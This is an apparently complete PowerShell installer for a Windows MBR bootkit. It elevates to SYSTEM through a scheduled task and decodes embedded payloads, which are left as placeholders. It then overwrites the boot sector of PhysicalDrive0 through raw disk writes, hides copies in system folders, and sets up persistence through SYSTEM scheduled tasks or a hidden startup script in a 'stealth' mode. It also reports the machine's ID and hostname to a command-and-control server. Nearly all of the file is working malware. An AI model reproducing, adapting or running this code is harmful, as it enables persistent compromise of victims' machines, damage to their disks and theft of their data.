param(
    [switch]$Core,
    [switch]$Uninstall,
    [switch]$Stealth,
    [string]$ServerIP = '10.0.2.2',
    [int]$ServerPort = 4444,
    [int]$LogPort = 8082,
    [int]$FilePort = 8083
)
$ErrorActionPreference = 'Continue'

$BootkitB64  = '__BOOTKIT__'
$GuardianB64 = '__GUARDIAN__'
$NetB64      = '__NETPAY__'
$PayloadB64  = '__PAYLOAD__'

function DecodeTo([string]$b64, [string]$path) {
    [System.IO.File]::WriteAllBytes($path, [Convert]::FromBase64String($b64))
}
function Get-StubSig($b) {
    return ($b[0] -eq 0xFA -and $b[1] -eq 0x31 -and $b[2] -eq 0xC0 -and $b[3] -eq 0x8E -and $b[4] -eq 0xD8 -and $b[5] -eq 0x8E)
}
function Get-Magic($b) {
    $m = [System.Text.Encoding]::ASCII.GetBytes('POLVF1')
    for ($i = 0; $i -lt $m.Length; $i++) { if ($b[416 + $i] -ne $m[$i]) { return $false } }
    return $true
}
function Is-OriginalMbr($b) {
    return (($b[510] -eq 0x55) -and ($b[511] -eq 0xAA) -and (-not (Get-StubSig $b)))
}

if (-not $Core) {
    $me = $MyInvocation.MyCommand.Path
    $extra = ''
    if ($Uninstall) { $extra = ' -Uninstall' }
    if ($Stealth) { $extra = $extra + ' -Stealth' }
    $tr = "powershell -NoProfile -ExecutionPolicy Bypass -File `"$me`" -Core$extra -ServerIP $ServerIP -ServerPort $ServerPort -LogPort $LogPort -FilePort $FilePort"
    schtasks /create /tn PolVF_install /tr "$tr" /sc once /st 00:00 /ru SYSTEM /f | Out-Null
    schtasks /run /tn PolVF_install | Out-Null
    Start-Sleep -Seconds 12
    schtasks /delete /tn PolVF_install /f | Out-Null
    if (Test-Path 'C:\ProgramData\polish_virus_install.log') { Get-Content 'C:\ProgramData\polish_virus_install.log' }
    else { 'installer core log not found' }
    exit
}

$log = 'C:\ProgramData\polish_virus_install.log'
"=== core start $(Get-Date -Format s) user=$env:USERNAME server=${ServerIP}:$ServerPort log=${LogPort} file=${FilePort} ===" | Out-File -Append -Encoding utf8 $log
function L($m) { "$(Get-Date -Format s) $m" | Out-File -Append -Encoding utf8 $log }

New-Item -ItemType Directory -Force -Path 'C:\hives' | Out-Null
DecodeTo $GuardianB64 'C:\hives\mbr_guardian.ps1'
DecodeTo $NetB64      'C:\hives\net_payload.ps1'
DecodeTo $PayloadB64  'C:\hives\payload.ps1'
Set-Content -Encoding ascii -Path 'C:\hives\run_payload.bat'    -Value 'powershell -NoProfile -ExecutionPolicy Bypass -File C:\hives\payload.ps1'
Set-Content -Encoding ascii -Path 'C:\hives\run_netpayload.bat' -Value 'powershell -NoProfile -ExecutionPolicy Bypass -File C:\hives\net_payload.ps1'
Set-Content -Encoding ascii -Path 'C:\hives\c2.conf'            -Value ("server={0}`r`nport={1}`r`nlogport={2}`r`nfileport={3}" -f $ServerIP, $ServerPort, $LogPort, $FilePort)
L "components decoded; c2.conf -> ${ServerIP}:$ServerPort (log $LogPort)"

Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public static class RawDiskPV {
    [DllImport("kernel32.dll", SetLastError=true, CharSet=CharSet.Auto)]
    static extern IntPtr CreateFile(string name, uint access, uint share, IntPtr sec, uint disp, uint flags, IntPtr templ);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool ReadFile(IntPtr h, byte[] buf, uint n, out uint read, IntPtr ov);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool WriteFile(IntPtr h, byte[] buf, uint n, out uint written, IntPtr ov);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool SetFilePointerEx(IntPtr h, long dist, out long np, uint method);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool FlushFileBuffers(IntPtr h);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool CloseHandle(IntPtr h);
    const uint GENERIC_READ=0x80000000, GENERIC_WRITE=0x40000000;
    const uint FILE_SHARE_READ=1, FILE_SHARE_WRITE=2, OPEN_EXISTING=3, FILE_BEGIN=0, FILE_FLAG_WRITE_THROUGH=0x80000000;
    static IntPtr Open(string path, uint access, long offset) {
        IntPtr h = CreateFile(path, access, FILE_SHARE_READ|FILE_SHARE_WRITE, IntPtr.Zero, OPEN_EXISTING, FILE_FLAG_WRITE_THROUGH, IntPtr.Zero);
        if (h == (IntPtr)(-1)) throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error());
        long np;
        if(!SetFilePointerEx(h, offset, out np, FILE_BEGIN)) { CloseHandle(h); throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error()); }
        return h;
    }
    public static byte[] ReadSectors(string path, long lba, int count) {
        byte[] buf = new byte[512L*count];
        IntPtr h = Open(path, GENERIC_READ, lba*512);
        try { uint rd; if(!ReadFile(h, buf, (uint)buf.Length, out rd, IntPtr.Zero)) throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error()); }
        finally { CloseHandle(h); }
        return buf;
    }
    public static void WriteSectors(string path, long lba, byte[] data) {
        IntPtr h = Open(path, GENERIC_READ|GENERIC_WRITE, lba*512);
        try { uint wr; if(!WriteFile(h, data, (uint)data.Length, out wr, IntPtr.Zero)) throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error()); FlushFileBuffers(h); }
        finally { CloseHandle(h); }
    }
}
"@

$disk = '\\.\PhysicalDrive0'

if ($Uninstall) {
    L '=== UNINSTALL requested ==='
    $names = @('mbr_guardian_boot','mbr_guardian_periodic','bootkit_payload','bootkit_net','bkdeploy','bknet','bkregdump','bkcmp')
    foreach ($n in $names) { & schtasks /delete /tn $n /f 2>$null | Out-Null }
    try {
        $csv = & schtasks /query /fo csv /nh 2>$null
        foreach ($line in $csv) {
            $first = ($line -split '","')[0].Trim('"')
            if ($first -match '^(bootkit_|mbr_guardian_)') { & schtasks /delete /tn $first /f 2>$null | Out-Null; L "deleted task $first" }
        }
    } catch {}
    L 'scheduled tasks removed (registry/TaskCache persistence cleared)'

    $orig = $null
    if (Test-Path 'C:\hives\mbr_orig.bin') { $t = [System.IO.File]::ReadAllBytes('C:\hives\mbr_orig.bin'); if (Is-OriginalMbr $t) { $orig = $t } }
    if (-not $orig) { $t = [RawDiskPV]::ReadSectors($disk, 1, 1); if (Is-OriginalMbr $t) { $orig = $t } }
    if ($orig) {
        [RawDiskPV]::WriteSectors($disk, 0, $orig)
        $chk = [RawDiskPV]::ReadSectors($disk, 0, 1)
        $ok = ($chk.Length -eq $orig.Length)
        if ($ok) { for ($i = 0; $i -lt 512; $i++) { if ($chk[$i] -ne $orig[$i]) { $ok = $false; break } } }
        if ($ok) { L 'MBR restored to ORIGINAL (bootkit removed from boot sector)' } else { L 'ERROR: MBR restore verification FAILED' }
    } else {
        L 'WARNING: original MBR unknown -> MBR left as-is (bootkit still active)'
    }

    Remove-Item 'C:\hives\bootkit.bin','C:\hives\mbr_orig.bin','C:\hives\mbr_guardian.ps1','C:\hives\net_payload.ps1','C:\hives\payload.ps1','C:\hives\run_payload.bat','C:\hives\run_netpayload.bat','C:\hives\c2.conf','C:\Windows\System32\drivers\etc\bootkit.bin','C:\Windows\System32\drivers\etc\mbr_orig.bin','C:\Windows\System32\drivers\etc\mbr_guardian.ps1','C:\ProgramData\bootkit.bin' -Force -ErrorAction SilentlyContinue
    L 'bootkit files removed (best effort)'

    $mid = ''
    try { $mid = (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Cryptography' -ErrorAction Stop).MachineGuid } catch {}
    if (-not $mid) { $mid = $env:COMPUTERNAME }
    $ts = (Get-Date).ToString('yyyy-MM-dd HH:mm:ss')
    $rec = "UNINSTALL|$mid|$ts|uninstalled|$env:COMPUTERNAME"
    L "record: $rec"
    try {
        $c = New-Object System.Net.Sockets.TcpClient
        $iar = $c.BeginConnect($ServerIP, $LogPort, $null, $null)
        if ($iar.AsyncWaitHandle.WaitOne(5000)) {
            $c.EndConnect($iar); $s = $c.GetStream()
            $b = [System.Text.Encoding]::ASCII.GetBytes($rec + "`n")
            $s.Write($b, 0, $b.Length); $s.Flush(); $c.Close()
            L "uninstall record SENT to ${ServerIP}:$LogPort"
        } else { $c.Close() }
    } catch {}
    L '=== UNINSTALL end ==='
    exit
}

$tpl  = [Convert]::FromBase64String($BootkitB64)
$cur  = [RawDiskPV]::ReadSectors($disk, 0, 1)
$isOurs   = ((Get-StubSig $cur) -or (Get-Magic $cur))
$hasMagic = (Get-Magic $cur)

# --- determine original MBR (for chainload) ---
if (-not $isOurs) {
    $origBytes = $cur
} else {
    $mo = $null
    if (Test-Path 'C:\hives\mbr_orig.bin') {
        $tmp = [System.IO.File]::ReadAllBytes('C:\hives\mbr_orig.bin')
        if (Is-OriginalMbr $tmp) { $mo = $tmp }
    }
    if ($mo) { $origBytes = $mo } else { $origBytes = [RawDiskPV]::ReadSectors($disk, 1, 1) }
}
if (Is-OriginalMbr $origBytes) {
    [RawDiskPV]::WriteSectors($disk, 1, $origBytes)
    [System.IO.File]::WriteAllBytes('C:\hives\mbr_orig.bin', $origBytes)
    L 'original MBR ensured at LBA1 and C:\hives\mbr_orig.bin'
} else {
    L 'WARNING: could not determine a valid original MBR'
}

# --- build target bootkit image: template + SPLICE bytes 440..511 from current MBR ---
$img = New-Object byte[] 512
[Array]::Copy($tpl, 0, $img, 0, 512)
[Array]::Copy($cur, 440, $img, 440, 72)
[System.IO.File]::WriteAllBytes('C:\hives\bootkit.bin', $img)

$hid = 'C:\Windows\System32\drivers\etc'
Copy-Item 'C:\hives\bootkit.bin'      "$hid\bootkit.bin"      -Force -ErrorAction SilentlyContinue
Copy-Item 'C:\hives\mbr_orig.bin'     "$hid\mbr_orig.bin"     -Force -ErrorAction SilentlyContinue
Copy-Item 'C:\hives\mbr_guardian.ps1' "$hid\mbr_guardian.ps1" -Force -ErrorAction SilentlyContinue
Copy-Item 'C:\hives\bootkit.bin'      'C:\ProgramData\bootkit.bin' -Force -ErrorAction SilentlyContinue

$equal = ($cur.Length -eq $img.Length)
if ($equal) { for ($i = 0; $i -lt 512; $i++) { if ($cur[$i] -ne $img[$i]) { $equal = $false; break } } }

if (-not $isOurs) { $status = 'installed' }
elseif ($hasMagic -and $equal) { $status = 'already_installed' }
else { $status = 'upgraded' }

if (-not $equal) {
    [RawDiskPV]::WriteSectors($disk, 0, $img)
    $chk = [RawDiskPV]::ReadSectors($disk, 0, 1)
    $ok = ($chk.Length -eq $img.Length)
    if ($ok) { for ($i = 0; $i -lt 512; $i++) { if ($chk[$i] -ne $img[$i]) { $ok = $false; break } } }
    if ($ok) { L "bootkit written to LBA0 (verified)"; if ($status -eq 'installed') { } }
    else { $status = 'install_failed'; L 'ERROR: LBA0 verification FAILED' }
} else {
    L 'LBA0 already equals target bootkit image (no write)'
}
L "STATE resolved -> status=$status (isOurs=$isOurs hasMagic=$hasMagic equal=$equal)"

$startup = 'C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup'
if ($Stealth) {
    New-Item -ItemType Directory -Force -Path $startup | Out-Null
    $vbs = 'CreateObject("WScript.Shell").Run "powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File C:\hives\net_payload.ps1", 0, False'
    Set-Content -Encoding ascii -Path "$startup\bootkit_agent.vbs" -Value $vbs
    L 'STEALTH: startup launcher installed (registry-free persistence)'
    $del = @('mbr_guardian_boot','mbr_guardian_periodic','bootkit_payload','bootkit_net','bkdeploy','bknet','bkregdump','bkcmp','bkwmi','bkwmi2')
    foreach ($n in $del) { & schtasks /delete /tn $n /f 2>$null | Out-Null }
    try {
        $csv = & schtasks /query /fo csv /nh 2>$null
        foreach ($line in $csv) {
            $first = ($line -split '","')[0].Trim('"')
            if ($first -match '^(bootkit_|mbr_guardian_)') { & schtasks /delete /tn $first /f 2>$null | Out-Null }
        }
    } catch {}
    L 'STEALTH: scheduled tasks removed (registry TaskCache cleared)'
    $status = $status + '_stealth'
} else {
    schtasks /create /tn mbr_guardian_boot     /tr "powershell -NoProfile -ExecutionPolicy Bypass -File C:\hives\mbr_guardian.ps1" /sc onstart /ru SYSTEM /f | Out-Null
    schtasks /create /tn mbr_guardian_periodic /tr "powershell -NoProfile -ExecutionPolicy Bypass -File C:\hives\mbr_guardian.ps1" /sc minute /mo 5 /ru SYSTEM /f | Out-Null
    schtasks /create /tn bootkit_payload       /tr "C:\hives\run_payload.bat"    /sc onstart /ru SYSTEM /f | Out-Null
    schtasks /create /tn bootkit_net           /tr "C:\hives\run_netpayload.bat" /sc onstart /ru SYSTEM /f | Out-Null
    Remove-Item "$startup\bootkit_agent.vbs" -Force -ErrorAction SilentlyContinue
    L 'tasks ensured: mbr_guardian_boot, mbr_guardian_periodic, bootkit_payload, bootkit_net'
}

$mid = ''
try { $mid = (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Cryptography' -ErrorAction Stop).MachineGuid } catch {}
if (-not $mid) { try { $mid = (Get-WmiObject Win32_ComputerSystemProduct).UUID } catch {} }
if (-not $mid) { $mid = $env:COMPUTERNAME }
$ts = (Get-Date).ToString('yyyy-MM-dd HH:mm:ss')
$rec = "INSTALL|$mid|$ts|$status|$env:COMPUTERNAME"
L "record: $rec"
try {
    $c = New-Object System.Net.Sockets.TcpClient
    $iar = $c.BeginConnect($ServerIP, $LogPort, $null, $null)
    if ($iar.AsyncWaitHandle.WaitOne(5000)) {
        $c.EndConnect($iar)
        $s = $c.GetStream()
        $b = [System.Text.Encoding]::ASCII.GetBytes($rec + "`n")
        $s.Write($b, 0, $b.Length); $s.Flush(); $c.Close()
        L "install record SENT to ${ServerIP}:$LogPort"
    } else { $c.Close(); L 'install record send TIMEOUT' }
} catch { L ("install record send FAIL: " + $_.Exception.Message) }
L '=== core end ==='
